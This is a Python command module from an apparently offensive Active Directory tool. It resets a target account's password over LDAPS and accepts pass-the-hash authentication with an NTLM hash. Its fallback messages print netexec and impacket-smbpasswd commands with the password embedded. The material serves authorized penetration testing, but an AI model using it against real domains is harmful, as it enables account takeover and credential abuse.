"""odin setpwd - set a password over LDAPS."""

import click
from rich.console import Console

from odin.banner import show_banner
from odin.common import validate_auth
from odin.core.connection import connect, die
from odin.core.modify import set_password

console = Console()


@click.command(name="setpwd")
@click.option("-H", "--host", required=True, help="Target DC IP or hostname.")
@click.option("-u", "--user", required=True, help="Username in user@domain format.")
@click.option("-p", "--pass", "password", default=None, help="Password.")
@click.option(
    "--hash",
    "ntlm_hash",
    default=None,
    help="NTLM hash for pass-the-hash auth (LM:NT or bare 32-char NT hash). Mutually exclusive with -p.",
)
@click.option("--target", required=True, help="Distinguished Name of the account to modify.")
@click.option("--newpwd", required=True, help="New password to set.")
@click.option("--gc", is_flag=True, default=False, help="Use Global Catalog mode (port 3268).")
def setpwd_cmd(host, user, password, ntlm_hash, target, newpwd, gc):
    """Set a user's password. Requires LDAPS (port 636) - plaintext LDAP is rejected."""
    show_banner()
    validate_auth(password, ntlm_hash)
    if not password and not ntlm_hash:
        die("Provide -p/--pass or --hash.")
    # setpwd always connects over SSL; plain LDAP cannot carry a password change safely.
    conn = connect(host, user, password, use_ssl=True, gc=gc, ntlm_hash=ntlm_hash)
    if not conn.server.ssl:
        conn.unbind()
        print("[-] setpwd requires LDAPS (port 636) — Active Directory refuses password changes over plaintext LDAP.")
        print(f"[*] Alternative: netexec smb {host} -u {user} -p {password} --password-change")
        print(f"[*] Or use: impacket-smbpasswd -newhashes :<NT_hash> <domain>/{user}:{password}@{host}")
        return

    ok = set_password(conn, target, newpwd)
    conn.unbind()

    if ok:
        console.print(f"[bold green][+][/bold green] Password set for: {target}")
    else:
        console.print(f"[bold red][-][/bold red] Failed to set password for: {target}")
